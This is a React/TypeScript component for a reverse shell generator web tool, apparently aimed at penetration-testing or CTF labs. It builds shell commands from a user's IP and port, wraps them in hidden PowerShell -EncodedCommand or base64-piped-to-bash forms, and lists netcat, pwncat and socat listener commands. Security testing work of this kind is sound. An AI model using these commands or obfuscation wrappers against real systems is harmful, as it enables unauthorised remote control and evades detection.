import { useEffect, useState } from "react";
import { Chips } from "@/components/museum/Chips";
import { bytesToBase64, powershellEncode, toBytes } from "@/lib/codec";
import { CopyButton } from "./CopyButton";
import { Results } from "./Results";
import { MARK, SHELLS, type Shell } from "./shells";

type Encoding = "raw" | "base64" | "url";

const ENCODINGS: { value: Encoding; label: string }[] = [
  { value: "raw", label: "Raw" },
  { value: "base64", label: "Base64" },
  { value: "url", label: "URL encoded" },
];

const LISTENERS = [
  { name: "Netcat with history and arrow keys", line: (port: string) => `rlwrap nc -lvnp ${port}` },
  { name: "Plain netcat", line: (port: string) => `nc -lvnp ${port}` },
  { name: "Pwncat", line: (port: string) => `pwncat-cs -lp ${port}` },
  {
    name: "Socat, full terminal",
    line: (port: string) => `socat file:\`tty\`,raw,echo=0 tcp-listen:${port}`,
  },
];

const POWERSHELL = "powershell -nop -w hidden -EncodedCommand";

function encode(shell: Shell, plain: string, encoding: Encoding): string {
  if (encoding === "url") return encodeURIComponent(plain);
  if (encoding === "base64") {
    return shell.runs === "powershell"
      ? `${POWERSHELL} ${powershellEncode(plain)}`
      : `echo "${bytesToBase64(toBytes(plain))}" | base64 -d | bash`;
  }
  return plain;
}

/** Remembers a value in this browser. Storage can be blocked: the tool works without it. */
function useRemembered(key: string, start: string) {
  const [value, setValue] = useState(start);
  useEffect(() => {
    try {
      const saved = localStorage.getItem(key);
      if (saved) setValue(saved);
    } catch {
      // Nothing to read.
    }
  }, [key]);
  const change = (next: string) => {
    setValue(next);
    try {
      localStorage.setItem(key, next);
    } catch {
      // Nothing to save.
    }
  };
  return [value, change] as const;
}

export function ReverseShells() {
  const [ip, setIp] = useRemembered("revshell_ip", "10.10.14.X");
  const [port, setPort] = useRemembered("revshell_port", "4444");
  const [id, setId] = useState(SHELLS[0].id);
  const [wanted, setWanted] = useState<Encoding>("raw");

  const shell = SHELLS.find((s) => s.id === id) ?? SHELLS[0];
  const host = ip.trim() || "10.10.14.X";
  const door = port.trim() || "4444";
  // Msfvenom runs on your own machine, and the encoded one is encoded already.
  const options = ENCODINGS.filter(({ value }) => shell.runs !== "encoded" || value !== "base64");
  const encoding =
    options.some((o) => o.value === wanted) && shell.runs !== "here" ? wanted : "raw";

  const plain =
    shell.runs === "encoded"
      ? `${POWERSHELL} ${powershellEncode(shell.line(host, door))}`
      : shell.line(host, door);
  const text = encode(shell, plain, encoding);
  const marked =
    encoding === "raw" && shell.runs !== "encoded"
      ? shell.line(MARK + host + MARK, MARK + door + MARK).split(MARK)
      : [text];

  return (
    <div className="grid gap-x-14 gap-y-12 lg:grid-cols-[minmax(0,2fr)_minmax(0,3.45fr)]">
      <section>
        <h2 className="title-section">Reverse shells</h2>
        <ul className="mt-5 grid sm:grid-cols-2 sm:gap-x-6 lg:grid-cols-1">
          {SHELLS.map((s) => (
            <li key={s.id} className="border-b border-line">
              <button
                type="button"
                aria-pressed={s.id === shell.id}
                onClick={() => setId(s.id)}
                className="w-full px-3 py-2.5 text-left font-semibold hover:bg-chip aria-pressed:bg-foreground aria-pressed:text-background"
              >
                {s.name}
              </button>
            </li>
          ))}
        </ul>
      </section>

      <div className="min-w-0">
        <div className="grid gap-4 sm:grid-cols-[4fr_3fr]">
          <label className="grid gap-2 font-semibold">
            Your IP
            <input
              className="field"
              value={ip}
              onChange={(e) => setIp(e.target.value)}
              autoComplete="off"
              spellCheck={false}
            />
          </label>
          <label className="grid gap-2 font-semibold">
            Port
            <input
              className="field"
              value={port}
              onChange={(e) => setPort(e.target.value)}
              inputMode="numeric"
              autoComplete="off"
            />
          </label>
        </div>

        {shell.runs !== "here" && (
          <div className="mt-5">
            <Chips label="Encoding" options={options} value={encoding} onChange={setWanted} />
          </div>
        )}

        <pre
          tabIndex={0}
          aria-label={`${shell.name} command`}
          className="on-ink mt-6 max-h-72 overflow-y-auto whitespace-pre-wrap px-5 py-5 text-[0.9375rem] leading-relaxed [overflow-wrap:anywhere] md:px-6 md:text-base"
        >
          <code>
            {marked.map((part, i) =>
              i % 2 ? (
                <span key={i} className="text-amber-400">
                  {part}
                </span>
              ) : (
                part
              ),
            )}
          </code>
        </pre>
        <div className="mt-4 flex flex-wrap items-start justify-between gap-x-8 gap-y-4">
          <p className="max-w-[40ch] flex-1 basis-56 leading-normal text-soft">{shell.note}</p>
          <CopyButton text={text} what="the command" className="pill pill-solid min-w-28" />
        </div>

        <h2 className="title-section mt-14">Catch it with</h2>
        <div className="mt-5">
          <Results rows={LISTENERS.map(({ name, line }) => ({ name, value: line(door) }))} />
        </div>
      </div>
    </div>
  );
}
